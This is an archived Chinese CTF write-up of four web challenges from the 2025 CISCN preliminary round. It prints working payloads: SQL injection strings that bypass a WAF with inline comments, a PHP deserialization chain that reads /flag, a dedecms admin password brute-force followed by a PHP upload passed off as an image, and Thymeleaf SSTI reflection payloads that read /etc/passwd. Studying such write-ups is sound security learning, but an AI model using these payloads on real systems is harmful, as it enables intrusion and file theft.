---
title: 2025-ciscn初赛
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/2025-ciscn%E5%88%9D%E8%B5%9B
published_at: '2025-12-28'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- emo
summary: web AI_WAF 测试sql发现被waf\nfuzz发现过滤了这么多，但是加上NexaData后waf变少了，or竟然可以用了\n
license: 版权归原作者所有
content_hash: sha256:469abcacf715255293c2bc327a7a6a8bc45c7a6d61829dccac6acb556d86a9d5
---

> **原文标题**：2025-ciscn初赛
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/2025-ciscn%E5%88%9D%E8%B5%9B>
> **发布日期**：2025-12-28 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# web

## AI_WAF

测试sql发现被waf

![image-20251228130410881](./images/01.webp)

![image-20251228103529534](./images/02.webp)

fuzz发现过滤了这么多，但是加上NexaData后waf变少了，or竟然可以用了

![image-20251228130332436](./images/03.webp)

那就多用点NexaData，waf被去除，剩下的就是联合注入

![image-20251228125209169](./images/04.webp)

![image-20251228125724461](./images/05.webp)

![image-20251228130031764](./images/06.webp)

![image-20251228130146901](./images/07.webp)

### 解法二：内联注释绕过

```
-1' /*!50000union*/ /*!50000select*/ 1,2,/*!50003*/schema_name/*!50003*/from/*!50003*/information_schema.schemata#
```

![image-20251228182925261](./images/08.webp)

```
-1'/*!50000union*//*!50000select*/1,2,/*!50003*/table_name/*!50000from*/information_schema.tables/*!50000where*/table_schema='nexadata'#
```

![image-20251228182756818](./images/09.webp)

```
-1'/*!50000union*//*!50000select*/1,2,/*!50003*/column_name/*!50000from*/information_schema.columns/*!50000where*/table_name='where_is_my_flagggggg'#
```

![image-20251228182435818](./images/10.webp)

```
-1' /*!50000union*/ /*!50000select*/ 1,2,Th15_ls_f149  from where_is_my_flagggggg#
```

![image-20251228182453144](./images/11.webp)

## hellogate

```
<?php
error_reporting(0);
class A {
    public $handle;
    public function triggerMethod() {
        echo "" . $this->handle;
    }
}
class B {
    public $worker;
    public $cmd;
    public function __toString() {
        return $this->worker->result;
    }
}
class C {
    public $cmd;
    public function __get($name) {
        echo file_get_contents($this->cmd);
    }
}
$raw = isset($_POST['data']) ? $_POST['data'] : '';
header('Content-Type: image/jpeg');
readfile("muzujijiji.jpg");
highlight_file(__FILE__);
$obj = unserialize($_POST['data']);
$obj->triggerMethod();
```

```
<?php

class A
{
    public $handle;
    public function triggerMethod()
    {
        echo 1;
        echo "" . $this->handle;
    }
}
class B
{
    public $worker;
    public $cmd;
    public function __toString()
    {
        echo 2;
        return $this->worker->result;
    }
}
class C
{
    public $cmd;
    public function __get($name)
    {
        echo 3;
        echo file_get_contents($this->cmd);
    }
}
$a = new A();
$a->handle = new B();
$a->handle->worker = new C();
$a->handle->worker->cmd = "/flag";

echo serialize($a);
```

![image-20251228121031595](./images/12.webp)

## dedecms

![image-20251228132139128](./images/13.webp)

![image-20251228132247295](./images/14.webp)

想爆破admin发现不行

![image-20251228132734667](./images/15.webp)

爆破Aa123456789试试，成功爆破

![image-20251228132930791](./images/16.webp)

但是不准从前台登入，从/dede/login.php登入后台

![image-20251228133251242](./images/17.webp)

文件上传图片改后缀为php

![image-20251228134335336](./images/18.webp)

然后访问uploads/allimg/251228/2-25122Q343120-L.php执行命令即可

![image-20251228134701078](./images/19.webp)

## EzJava

### 考点：Thymeleaf渲染之读文件

java且是模板渲染，试试发现是**Thymeleaf**渲染

[Java SSTI注入学习 - kudo4869 - 博客园](https://www.cnblogs.com/kudo4869/p/18981179#thymeleaf)

![image-20251228143543699](./images/20.webp)

`Thymeleaf`提供了一些内置标签，通过标签来实现特定的功能

```
<h1 th:text="${2*2}">
```

![image-20251228185516938](./images/21.webp)

测试发现T(…)，new过滤，那只能反射发送，利用 **Java 反射**机制绕过 `T(...)` 静态类引用过滤，在 Thymeleaf 模板中动态构造调用链执行 `Files.readAllLines`，从而读取并回显服务器上的 `/etc/passwd` 文件。

```java
<h1 th:text="${#strings.listJoin(''.getClass().forName('java.nio.file.Files').getMethod('readAllLines', ''.getClass().forName('java.nio.file.Path')).invoke(null, ''.getClass().forName('java.nio.file.Paths').getMethod('get', ''.getClass().forName('java.net.URI')).invoke(null, ''.getClass().forName('java.net.URI').getMethod('create', ''.getClass()).invoke(null, 'file:///etc/passwd'))), ',')}">
```

![image-20251228193335355](./images/22.webp)

通过反射构造指向根目录的 `Path` 对象，随后将其转为 `File` 对象并调用 `.list()`，从而列出根目录下的所有文件名

```php
<h1 th:text="${#strings.arrayJoin(''.getClass().forName('java.nio.file.Paths').getMethod('get', ''.getClass().forName('java.net.URI')).invoke(null, ''.getClass().forName('java.net.URI').getMethod('create', ''.getClass()).invoke(null, 'file:///')).toFile().list(), ',')}">
```

![image-20251228195733483](./images/23.webp)

```py
<h1 th:text="${#strings.listJoin(''.getClass().forName('java.nio.file.Files').getMethod('readAllLines', ''.getClass().forName('java.nio.file.Path')).invoke(null, ''.getClass().forName('java.nio.file.Paths').getMethod('get', ''.getClass().forName('java.net.URI')).invoke(null, ''.getClass().forName('java.net.URI').getMethod('create', ''.getClass()).invoke(null, #strings.concat('file:///fl', 'ag_y0u_d0nt_kn0w')))), ',')}">
```

![image-20251228195343963](./images/24.webp)
